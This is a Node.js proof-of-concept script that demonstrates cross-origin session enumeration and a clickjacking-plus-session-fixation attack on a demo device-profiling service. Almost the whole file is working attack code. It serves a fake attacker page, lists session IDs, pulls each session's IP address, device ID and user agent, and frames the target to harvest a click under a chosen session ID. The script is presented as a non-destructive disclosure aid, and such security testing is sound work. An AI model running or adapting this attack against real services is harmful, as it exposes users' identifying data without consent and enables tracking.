#!/usr/bin/env node
/**
 * oicu-exposure-poc.mjs — non-destructive proof of the two data-exposure
 * paths on the Keyring-relay demo at dev-jw.keyring.example.
 *
 *  1. Unauthenticated enumeration: any web origin can read /v1/sessions
 *     (all recent session ids) and then POST each id to /v1/grpc to get
 *     the full device profile (device_id, IP, UA, timezone, headers...).
 *
 *  2. Session fixation + clickjacking: the SPA takes ?session-id= from the
 *     URL, the site can be framed (no X-Frame-Options / frame-ancestors),
 *     and profiling starts on the first user interaction. A malicious page
 *     can frame the target with a chosen id, harvest one click, then read
 *     the victim's profile by that known id.
 *
 * Usage:
 *   node bots/oicu-exposure-poc.mjs                # enumeration only
 *   node bots/oicu-exposure-poc.mjs --fixation     # also run the framed-click test
 *   LIMIT=3 node bots/oicu-exposure-poc.mjs
 *
 * Nothing is written or modified. The fixation test creates one ordinary
 * demo session, which is what the site does for any visitor.
 */
import { chromium } from 'playwright';

const TARGET = process.env.TARGET || 'https://dev-jw.keyring.example';
const API = process.env.API || 'https://api-dev-jw.keyring.example';
const LIMIT = Number(process.env.LIMIT || 5);
const FIXATION = process.argv.includes('--fixation');
const FIX_ID = `oicu-poc-${Date.now()}-${Math.random().toString(36).slice(2, 8)}`;

const attackerHtml = `<!doctype html>
<html><body style="margin:0">
  <h3 style="font-family:sans-serif">unrelated page</h3>
  <iframe id="victim" src="${TARGET}/?session-id=${encodeURIComponent(FIX_ID)}"
          width="1000" height="760" style="border:1px solid #ccc"></iframe>
</body></html>`;

const browser = await chromium.launch({ headless: true });
const page = await browser.newPage();

// Serve the attacker page from a fake origin so browser CORS rules apply
// exactly as they would for a real phishing / malvertising page.
await page.route('http://attacker.local/**', (route) =>
  route.fulfill({ status: 200, contentType: 'text/html', body: attackerHtml }),
);
await page.goto('http://attacker.local/', { waitUntil: 'load' });

// ---- 1. cross-origin enumeration + profile reads -------------------------
const harvest = await page.evaluate(
  async ({ api, limit }) => {
    const list = await (await fetch(`${api}/v1/sessions?limit=100`)).json();
    const profiles = [];
    for (const s of list.sessions.slice(0, limit)) {
      const r = await fetch(`${api}/v1/grpc`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ 'session-id': s.sessionId }),
      });
      const j = await r.json();
      const p = j.profile_data || {};
      profiles.push({
        sessionId: s.sessionId,
        deviceId: p.device_id?.value ?? null,
        ip: p.ip_address?.true_ip?.value ?? null,
        userAgent: p.user_agent?.value ?? null,
        timezone: p.timezone_data?.location?.value ?? null,
        privateBrowsing: p.private_browsing_mode?.value ?? null,
      });
    }
    return { totalSessions: list.sessions.length, hasMore: list.hasMore, profiles };
  },
  { api: API, limit: LIMIT },
);

console.log('=== 1. cross-origin session enumeration ===');
console.log(JSON.stringify(harvest, null, 2));

// ---- 2. clickjacking + session fixation ---------------------------------
if (FIXATION) {
  console.log(`\n=== 2. framed click, fixed session id: ${FIX_ID} ===`);
  // Give the framed SPA time to hydrate its interaction gate.
  await page.waitForTimeout(3500);
  await page.mouse.move(400, 420);
  await page.mouse.click(400, 420);
  await page.waitForTimeout(500);
  await page.mouse.click(420, 440);
  await page.waitForTimeout(20000);

  const fixed = await page.evaluate(
    async ({ api, sid }) => {
      const r = await fetch(`${api}/v1/grpc`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ 'session-id': sid }),
      });
      const j = await r.json();
      const p = j.profile_data || {};
      return {
        httpStatus: r.status,
        sessionId: p.session_id?.value ?? null,
        deviceId: p.device_id?.value ?? null,
        ip: p.ip_address?.true_ip?.value ?? null,
        userAgent: p.user_agent?.value ?? null,
      };
    },
    { api: API, sid: FIX_ID },
  );
  console.log(JSON.stringify(fixed, null, 2));
}

await browser.close();
